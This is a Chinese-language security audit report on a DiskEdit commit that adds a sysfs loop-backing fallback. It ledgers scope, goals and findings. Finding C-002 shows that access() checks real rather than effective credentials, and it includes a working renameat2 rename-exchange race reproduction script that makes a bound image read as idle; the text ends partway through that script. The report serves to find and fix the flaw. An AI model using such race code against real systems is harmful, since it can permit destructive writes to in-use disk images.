# 审计视图 · A-65777a145d98 · revision 13

## 单元
- 状态：balanced
- 模式：full
- 问题：提交 b885761 对不可打开 loop 节点引入的 sysfs backing 回退，是否在所有可达权限、路径替换与身份不一致条件下仍保持 DiskEdit 的失败关闭边界，不会把未证实空闲的 backing 误判为空闲，也不会把不可信路径事实升级为可写授权依据？
- 对象根：/workspace
- 对象版本：b8857613b939427bb0d5e7e8a06c202cf9d19c14
- 范围依据：精确 diff 基线 0dea665eabac5026f954eac4f5db31b7f4a34483 到 b8857613b939427bb0d5e7e8a06c202cf9d19c14 的 5 个变更文件（开审时工作树干净，无未提交改动），并追踪 loop 占用判定的直接调用方、写入准入消费点、相关内核接口契约与既有测试。
- 冻结于：2026-12-25T13:44:27+08:00
- 冻结文件：已绑定 15 个文件的 sha256
- 前序单元：无
- 编制：作者 主审；裁决 用户；一手核 40 处；编制（均已实际执行）：主审（单元头、保证横轴、逐格源码一手阅读与范围结论、动态复现脚本编写与亲自重跑、对代理/复核/冷读结果逐条回源与最终裁决）；独立发现路 R1、R2（两个不同独立上下文，分别按 sysfs backing 路径身份保证与回退入口/凭据/写准入契约追保证，候选 CD-001..CD-012 已全部 resolve，工作记录留于对象外脚手架）；独立证伪复核路（独立上下文代理 falsify-1，对 C-002/C-007/C-008/C-003/C-009 证伪，主审回源后修订 3 条、keep 2 条，落 RV-002）；独立冷读上下文（独立上下文代理 cold-read-1，只给产物与对象根，主审逐条回源处置 15 项观察，修订 7 条、rebind 4 格、新增 C-028 与 12 条边界/负向结论并补 S-024..S-030 格，落 RV-003）。不建 closures 根关闭账（本次为只读代码安全评审，未修改对象代码实施防复发强制点，故未挂根 active finding 以非空 root_gap 明示根因未关闭）。加载：contract.md、format.md、audit.md、contract/process.md、contract/report.md、diff.md、security.md、adversarial.md、adversarial/known.md、verification.md、code.md、lang/rust.md、robustness.md、docs-config.md、derive.md、state-space.md、root-cause.md。state-space 判断：围绕句柄 fstat 身份、sysfs file_path 字符串、读者命名空间路径解析、目录链权限/挂载可写性四个维度交叉核对，不另交独立状态地图。
- 轻量依据：无

## 目标对账
- G-001 · violated · 来源 requested · 权限 preserve
  - 命题：不可打开 loop 节点的 sysfs backing 回退在不可信路径、符号链接、祖先目录可控、身份不匹配或信息缺失时不会把未知/被占用静默降级为空闲，也不会错误放行后续不可逆写操作。
  - 依据结论：C-002、C-007、C-028、C-009、C-003、C-004、C-005
  - 依据范围：（无）
  - 覆盖范围与限制：结论基于精确基线 0dea665e 到 b885761 的源码 diff、本机真实生产函数回退测试、同凭据/目录交换复现、私有 user+mount namespace 的只读挂载交换复现与内核源码核对。未在真实 loop 块设备上跑通端到端绑定-绕过-写盘字节破坏链（CD-005 仍 deferred、交接实验 AS-001 未在本受控环境完整执行）；跨 PID 命名空间 loop/backing_file 原始字节未动态读取，M3 跨根/命名空间分支含静态内核源码推导。AT_EACCESS 补丁只消除 C-002，不能消除 C-007 与 C-028。
- G-002 · limited · 来源 preserved · 权限 preserve
  - 命题：本次改动未意外改变非回退路径的既有占用判定契约、错误分类与跨平台编译边界，文档承诺与实现一致。
  - 依据结论：C-003、C-005、C-006、C-027、C-008、C-010、C-032、C-024
  - 依据范围：（无）
  - 覆盖范围与限制：非回退路径（节点可打开时 ENXIO 跳过、非 ENXIO Status 错误直返 Unknown 不查 sysfs、preflight 对 Unknown 拒写）与 core 纯策略模块边界在已核范围内保持；musl/windows-msvc/apple-darwin 三目标 `cargo check --all-targets --all-features` 实测 exit 0。限定项：跨目标 clippy 因基线既有 lint（occupancy.rs:372-374、filesystem/mod.rs:1813、tests/process_surface.rs:58,90）exit 101 未全绿（均不在本提交 diff 行内）；文档承诺一致性未完全达成——新增回退句对祖先 Unknown 与目标匹配短路优先级的表述顺序、access 凭据/EROFS 边界（C-032/C-024）以及基线继承挂载遍历旧句（C-010）存在失真或歧义，且测试门禁存在变异存活缺口（C-008）。未在 Windows/macOS 实机运行，DISKEDIT_ROOT=1 与 QEMU 载体套件未执行。

## 范围账
- S-001 · seen · crates/core/src/policy/loop_backing.rs:1-80 · 类型、公开入口与维度谓词 · 依据：C-029 · 读者：主审 · 覆盖：sampled · 格内结论：negative 2（C-009、C-029）
- S-002 · seen · crates/core/src/policy/loop_backing.rs:81-160 · 祖先与路径判定规则上半 · 依据：C-011 · 读者：主审 · 覆盖：sampled · 格内结论：boundary 1（C-011）
- S-003 · seen · crates/core/src/policy/loop_backing.rs:161-220 · 祖先与路径判定规则下半 · 依据：C-012 · 读者：主审 · 覆盖：default · 格内结论：negative 1（C-012）
- S-004 · seen · crates/core/src/policy/loop_backing.rs:221-260 · 单元测试 · 依据：C-013 · 读者：主审 · 覆盖：default · 格内结论：negative 1（C-013）
- S-005 · seen · crates/core/src/policy/mod.rs:1-5 · policy 模块导出 · 依据：C-006 · 读者：主审 · 覆盖：default · 格内结论：negative 2（C-006、C-027）
- S-006 · seen · src/platform/linux/occupancy.rs:1-65 · 导入与探测入口上半 · 依据：C-014 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-014）
- S-007 · seen · src/platform/linux/occupancy.rs:66-130 · 探测入口与回退接线 · 依据：C-015 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-015）
- S-008 · seen · src/platform/linux/occupancy.rs:480-540 · loop_backing_identity 与 sysfs 回退入口 · 依据：C-007 · 读者：主审 · 覆盖：sampled · 格内结论：finding 1（C-007）
- S-009 · seen · src/platform/linux/occupancy.rs:541-600 · sysfs 句柄解析与祖先权限核查 · 依据：C-002 · 读者：主审 · 覆盖：default · 格内结论：finding 2（C-002、C-028）
- S-010 · seen · src/platform/linux/occupancy.rs:601-665 · image_occupancy_with 与来源上半 · 依据：C-016 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-016）
- S-011 · seen · src/platform/linux/occupancy.rs:666-730 · image_occupancy_source 回退分支 · 依据：C-017 · 读者：主审 · 覆盖：sampled · 格内结论：negative 2（C-003、C-017） / boundary 1（C-001）
- S-012 · seen · src/platform/linux/occupancy.rs:1630-1700 · 既有测试调整一 · 依据：C-018 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-018）
- S-013 · seen · src/platform/linux/occupancy.rs:1701-1765 · 既有测试调整二 · 依据：C-019 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-019）
- S-014 · seen · src/platform/linux/occupancy.rs:1766-1830 · 既有测试调整三 · 依据：C-030 · 读者：主审 · 覆盖：sampled · 格内结论：finding 1（C-008） / boundary 1（C-030）
- S-015 · seen · src/platform/linux/occupancy.rs:1831-1895 · 新增回退测试一 · 依据：C-020 · 读者：主审 · 覆盖：sampled · 格内结论：boundary 1（C-020）
- S-016 · seen · src/platform/linux/occupancy.rs:1896-1960 · 新增回退测试二 · 依据：C-031 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-021） / boundary 1（C-031）
- S-017 · seen · src/platform/linux/occupancy.rs:1961-2045 · 新增回退测试三 · 依据：C-022 · 读者：主审 · 覆盖：sampled · 格内结论：negative 1（C-022）
- S-018 · seen · docs/en/internals.md:30-40 · 英文 internals 第35行段落 · 依据：C-032 · 读者：主审 · 覆盖：default · 格内结论：boundary 2（C-010、C-032）
- S-019 · seen · docs/en/internals.md:165-191 · 英文 loop 与 swap 契约段落 · 依据：C-023 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-023）
- S-020 · seen · docs/zh/internals.md:30-40 · 中文 internals 第35行段落 · 依据：C-024 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-024）
- S-021 · seen · docs/zh/internals.md:165-191 · 中文 loop 与 swap 契约段落 · 依据：C-025 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-025）
- S-022 · seen · src/app/decide/admission/usage.rs:33-50 · UsageReading 三态归一与 admits · 依据：C-026 · 读者：主审 · 覆盖：default · 格内结论：negative 2（C-004、C-026） / boundary 1（C-040）
- S-023 · seen · src/app/execute/preflight.rs:1180-1205 · verify_occupancy 重探与比较 · 依据：C-005 · 读者：主审 · 覆盖：default · 格内结论：negative 1（C-005）
- S-024 · seen · src/app/execute/preflight.rs:1549-1590 · reprobe 按计划占用范围重探与 LVM 分支 · 依据：C-033 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-033）
- S-025 · seen · src/app/observe/resize.rs:190-205 · 镜像 PV resize 的 occupancy_for_lvm 选择 · 依据：C-034 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-034）
- S-026 · seen · src/app/decide/command/resize/mod.rs:482-505 · resize 计划占用快照 OccupancyScope 选择 · 依据：C-035 · 读者：主审 · 覆盖：default · 格内结论：negative 1（C-035）
- S-027 · seen · src/app/decide/admission/usage.rs:190-260 · admit_whole_occupancy 与分区准入分派 · 依据：C-036 · 读者：主审 · 覆盖：sampled · 格内结论：boundary 1（C-036）
- S-028 · seen · src/app/decide/admission/undo.rs:225-255 · undo 回写前整目标与分区占用拒绝 · 依据：C-037 · 读者：主审 · 覆盖：default · 格内结论：negative 1（C-037）
- S-029 · seen · src/app/observe/snapshot.rs:432-449 · capture_recover 恢复现场占用采集 · 依据：C-038 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-038）
- S-030 · seen · src/app/observe/snapshot.rs:168-186 · 镜像分区内容使用事实采集契约 · 依据：C-039 · 读者：主审 · 覆盖：default · 格内结论：boundary 1（C-039）

## 速览索引
- C-001 · boundary · active · cli_default · src/platform/linux/occupancy.rs:687-725 · 未挂根（无缺口说明）
- C-002 · finding · active · deployment_dependent · src/platform/linux/occupancy.rs:549-584 · 未挂根（有缺口说明）
- C-003 · negative · active · src/platform/linux/occupancy.rs:478-485 · 未挂根（无缺口说明）
- C-004 · negative · active · src/platform/linux/occupancy.rs:714-723 · 未挂根（无缺口说明）
- C-005 · negative · active · src/app/execute/preflight.rs:1180-1205 · 未挂根（无缺口说明）
- C-006 · negative · active · crates/core/src/policy/mod.rs:1-5 · 未挂根（无缺口说明）
- C-007 · finding · active · deployment_dependent · src/platform/linux/occupancy.rs:493 · 未挂根（有缺口说明）
- C-008 · finding · active · test_gate · src/platform/linux/occupancy.rs:1771 · 未挂根（有缺口说明）
- C-009 · negative · active · crates/core/src/policy/loop_backing.rs:15 · 未挂根（无缺口说明）
- C-010 · boundary · active · docs/en/internals.md:33 · 未挂根（无缺口说明）
- C-011 · boundary · active · crates/core/src/policy/loop_backing.rs:90 · 未挂根（无缺口说明）
- C-012 · negative · active · crates/core/src/policy/loop_backing.rs:175 · 未挂根（无缺口说明）
- C-013 · negative · active · crates/core/src/policy/loop_backing.rs:223 · 未挂根（无缺口说明）
- C-014 · negative · active · src/platform/linux/occupancy.rs:10 · 未挂根（无缺口说明）
- C-015 · negative · active · src/platform/linux/occupancy.rs:68 · 未挂根（无缺口说明）
- C-016 · negative · active · src/platform/linux/occupancy.rs:608 · 未挂根（无缺口说明）
- C-017 · negative · active · src/platform/linux/occupancy.rs:670 · 未挂根（无缺口说明）
- C-018 · negative · active · src/platform/linux/occupancy.rs:1636 · 未挂根（无缺口说明）
- C-019 · negative · active · src/platform/linux/occupancy.rs:1705 · 未挂根（无缺口说明）
- C-020 · boundary · active · src/platform/linux/occupancy.rs:1835 · 未挂根（无缺口说明）
- C-021 · negative · active · src/platform/linux/occupancy.rs:1900 · 未挂根（无缺口说明）
- C-022 · negative · active · src/platform/linux/occupancy.rs:1981 · 未挂根（无缺口说明）
- C-023 · boundary · active · docs/en/internals.md:171 · 未挂根（无缺口说明）
- C-024 · boundary · active · docs/zh/internals.md:33 · 未挂根（无缺口说明）
- C-025 · boundary · active · docs/zh/internals.md:171 · 未挂根（无缺口说明）
- C-026 · negative · active · src/app/decide/admission/usage.rs:35 · 未挂根（无缺口说明）
- C-027 · negative · active · crates/core/src/policy/mod.rs:4 · 未挂根（无缺口说明）
- C-028 · finding · active · deployment_dependent · src/platform/linux/occupancy.rs:565 · 未挂根（有缺口说明）
- C-029 · negative · active · crates/core/src/policy/loop_backing.rs:15 · 未挂根（无缺口说明）
- C-030 · boundary · active · src/platform/linux/occupancy.rs:1769 · 未挂根（无缺口说明）
- C-031 · boundary · active · src/platform/linux/occupancy.rs:1899 · 未挂根（无缺口说明）
- C-032 · boundary · active · docs/en/internals.md:33 · 未挂根（无缺口说明）
- C-033 · boundary · active · src/app/execute/preflight.rs:1557 · 未挂根（无缺口说明）
- C-034 · boundary · active · src/app/observe/resize.rs:190 · 未挂根（无缺口说明）
- C-035 · negative · active · src/app/decide/command/resize/mod.rs:489 · 未挂根（无缺口说明）
- C-036 · boundary · active · src/app/decide/admission/usage.rs:193 · 未挂根（无缺口说明）
- C-037 · negative · active · src/app/decide/admission/undo.rs:231 · 未挂根（无缺口说明）
- C-038 · boundary · active · src/app/observe/snapshot.rs:437 · 未挂根（无缺口说明）
- C-039 · boundary · active · src/app/observe/snapshot.rs:172 · 未挂根（无缺口说明）
- C-040 · boundary · active · src/app/observe/new.rs:158 · 未挂根（无缺口说明）

## 结论
- 口径：有效结论 40 条（finding 4 / negative 20 / boundary 16）、范围格 30 格、目标 2 项；账平只表示账内自洽，不构成对对象的通过或放行。
### C-002 · finding · active
- 所属格：S-009
- 陈述：
```
事实 → 影响：
事实：`path_chain_manipulability` 在 occupancy.rs:550 取 `geteuid()` 做属主比较，却在第 565 行用 `libc::access(..., W_OK)` 判目录写权限。Linux 内核 `fs/open.c:377-437` 明确 `access` 使用 real uid/gid 并把 fsuid/fsgid 切到 real uid/gid、非 root real uid 清空 `cap_effective`；它不代表当前进程的有效组/有效能力写权限。core 纯函数 `directory_entry_manipulable`（loop_backing.rs:59-65）只把 `dir_uid==euid` 或 `access` 可写判为可操纵，因此在 rgid≠egid（且无对应补充组）或有效 `CAP_DAC_OVERRIDE` 场景返回 `Some(false)` → 目录链聚合为 `NonReplaceable`。
复现与对照（本机 Linux 5.15 实测，真实未改生产函数 `image_occupancy_source` 与 `observe_backing_path_identity`）：在内层目录 `d`（uid=4000, gid=3000, mode=0070，父链 root 0555/0755）中放目标文件 T 与另一文件 Q，预先打开 T 句柄模拟 loop 持有 backing（loop 节点不可打开由单测接缝注入），用 `/proc/self/fd/<T fd>` 的 `read_link`（内核同为 `d_path`）动态取 T 当下内核路径作为 `backing_file` 来源。独立普通攻击进程（uid=2000, rgid=egid=3000，与 DiskEdit 不同 uid）循环执行 `renameat2(RENAME_EXCHANGE)`；DiskEdit 子进程为 euid=2001、rgid=2001、egid=3000、无补充组，`access(W_OK)` 实测返回 -1 而代码判 `chain=NonReplaceable`。8 秒内未改代码产生 `idle=27249`（目标 T 句柄身份始终未变）；仅把 `libc::access` 改成 `faccessat(..., AT_EACCESS)` 后同样攻击产生 `idle=0`（`chain=Replaceable`）。自包含脚本重放亦得 `SUMMARY vuln_idle=27249 ... fixed_idle=0 ...`，退出码 0。
影响：前置 loop 在检查前已绑定目标 T 且全程未解绑；误排的 loop 走到 occupancy.rs:710-711 `continue` 后落到 btrfs 非多设备分支返回 `Occupancy::Idle`（非 btrfs 镜像）。`UsageReading::of` 与 `admit_whole_occupancy` 对 `Idle` 放行，`verify_occupancy` 在快照也是 Idle 时接受 `Idle`。因此这不是文档允许的“检查后新创建的 loop”时点边界，而是**检查时点对既有绑定 loop 的误判**。最坏后果是写准入放行对仍被 loop 映射的镜像写表/内容操作，破坏数据。不可逆：会（触发写表或破坏性内容写入后不可由占用闸回滚）。
可达前提：非默认凭证部署（setgid/包装器或 launcher 造成 rgid≠egid 且无补充组覆盖、或有效能力配置）+ 攻击者对该目录有有效组写权限 + 目标 loop 节点对 DiskEdit 不可打开 + 同目录存在另一文件可交换 + 目标镜像为非 btrfs 普通文件。普通交互式 shell 下 `ruid==euid` 且无附加能力时不满足该前提。已加载对抗册与验证册并做了放行/拒绝两侧与反向修复对照。
```
- 证据：
  - read · src/platform/linux/occupancy.rs:549-584 · 引文原文：
```
fn path_chain_manipulability(p: &std::path::Path) -> PathReplaceability {
    let euid = unsafe { libc::geteuid() } as u32;
    let mut chain = PathReplaceability::NonReplaceable;
    for dir in p.ancestors().skip(1) {
        if dir.as_os_str().is_empty() {
            continue;
        }
        let Ok(meta) = std::fs::metadata(dir) else {
            return PathReplaceability::Unknown;
        };
        if !meta.is_dir() {
            return PathReplaceability::Unknown;
        }
        let Ok(c_dir) = CString::new(dir.as_os_str().as_bytes()) else {
            return PathReplaceability::Unknown;
        };
        let access = if unsafe { libc::access(c_dir.as_ptr(), libc::W_OK) } == 0 {
            AncestorAccess::Writable
        } else {
            match io::Error::last_os_error().raw_os_error() {
                Some(libc::EACCES) | Some(libc::EROFS) | Some(libc::EPERM) => {
                    AncestorAccess::NotWritable
                }
                _ => AncestorAccess::Error,
            }
        };
        chain = merge_ancestor_manipulability(
            chain,
            directory_entry_manipulable(euid, meta.uid(), access),
        );
        if chain != PathReplaceability::NonReplaceable {
            return chain;
        }
    }
    chain
}
```
  - read · src/platform/linux/occupancy.rs:565 · 「let access = if unsafe { libc::access(c_dir.as_ptr(), libc::W_OK) } == 0 {」
  - read · src/platform/linux/occupancy.rs:577 · 「directory_entry_manipulable(euid, meta.uid(), access),」
  - read · crates/core/src/policy/loop_backing.rs:54-67 · 引文原文：
```
pub fn directory_entry_manipulable(
    euid: u32,
    dir_uid: u32,
    access: AncestorAccess,
) -> Option<bool> {
    if euid == 0 || dir_uid == euid {
        return Some(true);
    }
    match access {
        AncestorAccess::Writable => Some(true),
        AncestorAccess::NotWritable => Some(false),
        AncestorAccess::Error => None,
    }
}
```
  - read · src/platform/linux/occupancy.rs:705-724 · 引文原文：
```
            Err(LoopBackingError::NodeUnopenable(error)) => {
                let obs = observe_backing(&name);
                match classify_unopenable_loop_backing(&obs, target_identity) {
                    LoopFallback::Unbound => continue,
                    LoopFallback::Identity(dev, ino) => {
                        if !same_file_identity(target_identity, (dev, ino)) {
                            continue;
                        }
                    }
                    LoopFallback::Unknown(reason) => {
                        return Ok(Occupancy::Unknown {
                            why: format!(
                                "loop {name} cannot be opened ({error}) and occupancy of {} \
                                 cannot be ruled out: {}",
                                path.display(),
                                reason.phrase()
                            ),
                        });
                    }
                }
```
  - read · src/app/decide/admission/usage.rs:33-49 · 引文原文：
```
    pub(crate) fn of(occupancy: &Occupancy) -> Self {
        match occupancy {
            Occupancy::Idle => Self::Idle,
            Occupancy::Used { evidence }
            | Occupancy::Mounted { evidence }
            | Occupancy::UsedByDeviceMapper { evidence } => Self::Occupied(evidence.clone()),
            Occupancy::MultiDeviceBtrfsMember { evidence } => {
                Self::MultiDeviceMember(evidence.clone())
            }
            Occupancy::Unknown { why } => Self::Unknown(why.clone()),
        }
    }

    /// 只有明确空闲才放行。
    pub(crate) fn admits(&self) -> bool {
        matches!(self, Self::Idle)
    }
```
  - read · src/app/decide/admission/usage.rs:191-200 · 引文原文：
```
pub(crate) fn admit_whole_occupancy(what: &str, occupancy: &Occupancy) -> Option<UsageBlock> {
    match UsageReading::of(occupancy) {
        UsageReading::Idle => None,
        UsageReading::Occupied(evidence) => Some(UsageBlock::Occupied(evidence)),
        UsageReading::MultiDeviceMember(evidence) => Some(UsageBlock::MultiDeviceMember {
            what: what.to_owned(),
            evidence,
        }),
        UsageReading::Unknown(why) => Some(UsageBlock::Unknown(why)),
    }
```
  - primary · 版次 Linux v6.12 上游源码（torvalds/linux fs/open.c，本地下载核对） · fs/open.c:377-437 · 「* access() needs to use the real uid/gid, not the effective uid/gid.  * We do this by temporarily clearing all FS-related capabilities and  * switching the fsuid/fsgid around to the real ones.  *  * Creating new credentials is expensive, so we try to skip doing it,  * which we can if the result would match what we already got.  */ static bool access_need_override_creds(int flags) { 	const struct cred *cred;  	if (flags & AT_EACCESS) 		return false;  	cred = current_cred(); 	if (!uid_eq(cred->fsuid, cred->uid) || 	    !gid_eq(cred->fsgid, cred->gid)) 		return true;  	if (!issecure(SECURE_NO_SETUID_FIXUP)) { 		kuid_t root_uid = make_kuid(cred->user_ns, 0); 		if (!uid_eq(cred->uid, root_uid)) { 			if (!cap_isclear(cred->cap_effective)) 				return true; 		} else { 			if (!cap_isidentical(cred->cap_effective, 			    cred->cap_permitted)) 				return true; 		} 	}  	return false; }  static const struct cred *access_override_creds(void) { 	const struct cred *old_cred; 	struct cred *override_cred;  	override_cred = prepare_creds(); 	if (!override_cred) 		return NULL;  	/* 	 * XXX access_need_override_creds performs checks in hopes of skipping 	 * this work. Make sure it stays in sync if making any changes in this 	 * routine. 	 */  	override_cred->fsuid = override_cred->uid; 	override_cred->fsgid = override_cred->gid;  	if (!issecure(SECURE_NO_SETUID_FIXUP)) { 		/* Clear the capabilities if we switch to a non-root user */ 		kuid_t root_uid = make_kuid(override_cred->user_ns, 0); 		if (!uid_eq(override_cred->uid, root_uid)) 			cap_clear(override_cred->cap_effective); 		else 			override_cred->cap_effective = 				override_cred->cap_permitted; 	}」
  - run · `/tmp/diskedit-audit-scaffold/run_race_repro.sh /workspace` · exit 0 · 完整未筛选汇总行：SUMMARY vuln_idle=27249 vuln_unknown=175445 vuln_used=164360 fixed_idle=0 fixed_unknown=34824 fixed_used=265883。两段测试进程均 exit 0，脚本 exit 0；漏洞段 stderr 为 child euid=2001 access_W_OK_ret=-1 chain=NonReplaceable，对照段为 access_W_OK_ret=-1 chain=Replaceable。脚本用 mktemp 目录复制源码、独立 target 目录，跑完自删临时副本与 /opt 测试目录；脚本全文快照附于同批 repro.files。
  - repro · 步骤原文：
```
在 Linux root 环境（需 /opt 可写且 /opt、/ 目录链非当前非 root euid 可写，已在本机 root 验证）执行以下自包含命令；脚本内嵌完整 Rust 测试模块，自动复制对象源到一次性 mktemp 目录、先跑未改代码、再用 Python 断言唯一匹配后把 `libc::access` 替换为 `faccessat(AT_FDCWD,...,AT_EACCESS)` 跑对照，最后核对漏洞版 idle>0 且对照版 idle==0，退出码非 0 则整体失败并清理临时目录：

bash run_race_repro.sh /workspace

核心构造（完整实现见 files 快照）：
- d 目录 chown 4000:3000、chmod 0070，父链 base 0755、/opt 0755、/ 0755 归 root。
- T=img、Q=other 各 1MiB（全零/0x55）mode 0644；预先 File::open(d/img) 持有 T 句柄，`read_link(/proc/self/fd/<fd>)` 每次动态取内核 `d_path` 当前路径后调用真实 `observe_backing_path_identity`（与 `observe_sysfs_backing` 在 trim 后调用同一函数）。
- 攻击者子进程 setgroups(0)、setresgid(3000,3000,3000)、setresuid(2000,2000,2000)，循环 SYS_renameat2(RENAME_EXCHANGE)。
- DiskEdit 子进程 setgroups(0)、setresgid(2001,3000,3000)、setresuid(2001,2001,2001)，调用真实 `image_occupancy_source`（read_loop_identity 接缝返回 NodeUnopenable(PermissionDenied)）。
```
结果：本机从 /workspace 完整重放退出码 0：vuln 段 8s 得 idle=27249 unknown=175445 used=164360 other=0，backing_handle_still 句柄身份不变（同一次运行示例为 (50,2145528)）；fixed 段 8s 得 idle=0 unknown=34824 used=265883 other=0；输出 SUMMARY vuln_idle=27249 vuln_unknown=175445 vuln_used=164360 fixed_idle=0 fixed_unknown=34824 fixed_used=265883。此前独立一次 8s 运行也得 idle=20082 vs 修复后 idle=0。
预期判据：未改代码：在 `access(W_OK)=EACCES` 且 `chain=NonReplaceable` 的条件下，目标 T 仍被打开的 backing 句柄持有时出现 `Occupancy::Idle`（idle>0）。修复后（有效凭证 AT_EACCESS 判定）：同一攻击与目录布局下 `chain=Replaceable`，不匹配身份一律 Unknown、匹配身份 Used，`idle==0`。
文件快照：run_race_repro.sh
```
#!/usr/bin/env bash
# Self-contained replay for the unopenable-loop NonReplaceable credential mismatch.
# Requires: Linux root (chown/setresuid/setgroups), /opt writable on a non-world-writable dir chain, rustc/cargo and C toolchain.
set -u
SRC_ROOT="${1:-/workspace}"
WORK="$(mktemp -d /tmp/diskedit-race-verify.XXXXXX)"
cleanup() {
  # The Rust parent test removes its own /opt/diskedit-race-repro-<child-pid> directory; remove only our own mktemp dir here.
  rm -rf "$WORK"
}
trap cleanup EXIT

mkdir -p "$WORK/src"
tar -C "$SRC_ROOT" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C "$WORK/src" -xf - || exit 90
if [ -f "$SRC_ROOT/Cargo.lock" ]; then
  cp "$SRC_ROOT/Cargo.lock" "$WORK/src/Cargo.lock"
fi
cat >> "$WORK/src/src/platform/linux/occupancy.rs" <<'RS_EOF'


#[cfg(test)]
mod credential_race_repro {
    use super::*;
    use std::ffi::CString;
    use std::os::unix::ffi::OsStrExt;
    use std::time::{Duration, Instant};

    #[test]
    fn real_credential_mismatch_can_turn_bound_target_into_idle() {
        if std::env::var_os("DISKEDIT_REPRO_RACE_CHILD").is_some() {
            run_child();
            return;
        }
        let base = format!("/opt/diskedit-race-repro-{}", std::process::id());
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).unwrap();
        std::fs::set_permissions(&base, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        let d = Path::new(&base).join("d");
        std::fs::create_dir(&d).unwrap();
        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::chown(cd.as_ptr(), 4000, 3000) }, 0);
        assert_eq!(unsafe { libc::chmod(cd.as_ptr(), 0o070) }, 0);
        let p_img = d.join("img");
        let p_other = d.join("other");
        for (p, byte) in [(&p_img, 0u8), (&p_other, 0x55u8)] {
            let mut f = std::fs::OpenOptions::new().create(true).write(true).truncate(true).open(p).unwrap();
            let buf = vec![byte; 1024 * 1024];
            std::io::Write::write_all(&mut f, &buf).unwrap();
            f.set_permissions(std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();
            let cp = CString::new(p.as_os_str().as_bytes()).unwrap();
            assert_eq!(unsafe { libc::chown(cp.as_ptr(), 2001, 4000) }, 0);
            assert_eq!(unsafe { libc::chmod(cp.as_ptr(), 0o644) }, 0);
        }
        let tmeta = std::fs::metadata(&p_img).unwrap();
        let sysfs = Path::new(&base).join("sys");
        std::fs::create_dir_all(sysfs.join("block/loop9/loop")).unwrap();
        std::fs::write(sysfs.join("block/loop9/loop/backing_file"), format!("{}\n", p_img.display())).unwrap();
        let swaps = Path::new(&base).join("swaps");
        std::fs::write(&swaps, b"Filename Type Size Used Priority\n").unwrap();

        let out = std::process::Command::new(std::env::current_exe().unwrap())
            .arg("--exact")
            .arg("platform::linux::occupancy::credential_race_repro::real_credential_mismatch_can_turn_bound_target_into_idle")
            .arg("--test-threads=1")
            .arg("--nocapture")
            .env("DISKEDIT_REPRO_RACE_CHILD", "1")
            .env("REPRO_BASE", &base)
            .env("REPRO_T_DEV", tmeta.dev().to_string())
            .env("REPRO_T_INO", tmeta.ino().to_string())
            .output()
            .unwrap();
        let _ = std::fs::remove_dir_all(&base);
        println!("CHILD STDOUT:\n{}", String::from_utf8_lossy(&out.stdout));
        println!("CHILD STDERR:\n{}", String::from_utf8_lossy(&out.stderr));
        assert!(out.status.success(), "child failed: {}", out.status);
    }

    fn run_child() {
        let base = std::path::PathBuf::from(std::env::var("REPRO_BASE").unwrap());
        let t_dev: u64 = std::env::var("REPRO_T_DEV").unwrap().parse().unwrap();
        let t_ino: u64 = std::env::var("REPRO_T_INO").unwrap().parse().unwrap();
        let d = base.join("d");
        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();
        let c_img = CString::new("img").unwrap();
        let c_other = CString::new("other").unwrap();

        // Hold T open like a loop backing file: fd metadata identity stays T across renames.
        let backing_handle = File::open(d.join("img")).unwrap();
        assert_eq!(backing_handle.metadata().unwrap().ino(), t_ino);
        let fd_link = format!("/proc/self/fd/{}", backing_handle.as_raw_fd());
        // Verify procfs magic symlink resolves via kernel d_path to current T path before any rename.
        assert_eq!(std::fs::read_link(&fd_link).unwrap(), d.join("img"));

        let dirfd = unsafe { libc::open(cd.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY) };
        assert!(dirfd >= 0);
        let mut deadline_ts = libc::timespec { tv_sec: 0, tv_nsec: 0 };
        unsafe { libc::clock_gettime(libc::CLOCK_MONOTONIC, &mut deadline_ts) };
        deadline_ts.tv_sec += 8;

        unsafe {
            let pid = libc::fork();
            assert!(pid >= 0);
            if pid == 0 {
                if libc::setgroups(0, std::ptr::null()) != 0
                    || libc::setresgid(3000, 3000, 3000) != 0
                    || libc::setresuid(2000, 2000, 2000) != 0
                {
                    libc::_exit(10);
                }
                let mut now = deadline_ts;
                loop {
                    libc::syscall(
                        libc::SYS_renameat2,
                        dirfd,
                        c_img.as_ptr(),
                        dirfd,
                        c_other.as_ptr(),
                        libc::RENAME_EXCHANGE,
                    );
                    libc::clock_gettime(libc::CLOCK_MONOTONIC, &mut now);
                    if now.tv_sec > deadline_ts.tv_sec
                        || (now.tv_sec == deadline_ts.tv_sec && now.tv_nsec >= deadline_ts.tv_nsec)
                    {
                        break;
                    }
                }
                libc::_exit(0);
            }

            assert_eq!(libc::close(dirfd), 0);
            assert_eq!(libc::setgroups(0, std::ptr::null()), 0);
            assert_eq!(libc::setresgid(2001, 3000, 3000), 0);
            assert_eq!(libc::setresuid(2001, 2001, 2001), 0);
            assert_eq!(libc::geteuid(), 2001);
            let acc = libc::access(cd.as_ptr(), libc::W_OK);
            let chain = path_chain_manipulability(&d.join("img"));
            eprintln!("child euid={} access_W_OK_ret={} chain={chain:?}", libc::geteuid(), acc);

            let sysfs = base.join("sys");
            let swaps = base.join("swaps");
            let label = d.join("img");
            let mut counts = (0usize, 0usize, 0usize, 0usize); // idle, unknown, used, other
            let start = Instant::now();
            let run_for = Duration::from_secs(8);
            while start.elapsed() < run_for {
                let occ = image_occupancy_source(
                    &sysfs,
                    &swaps,
                    OccupancySource::Path(&label),
                    (t_dev, t_ino),
                    false,
                    |_| {
                        Err(LoopBackingError::NodeUnopenable(io::Error::new(
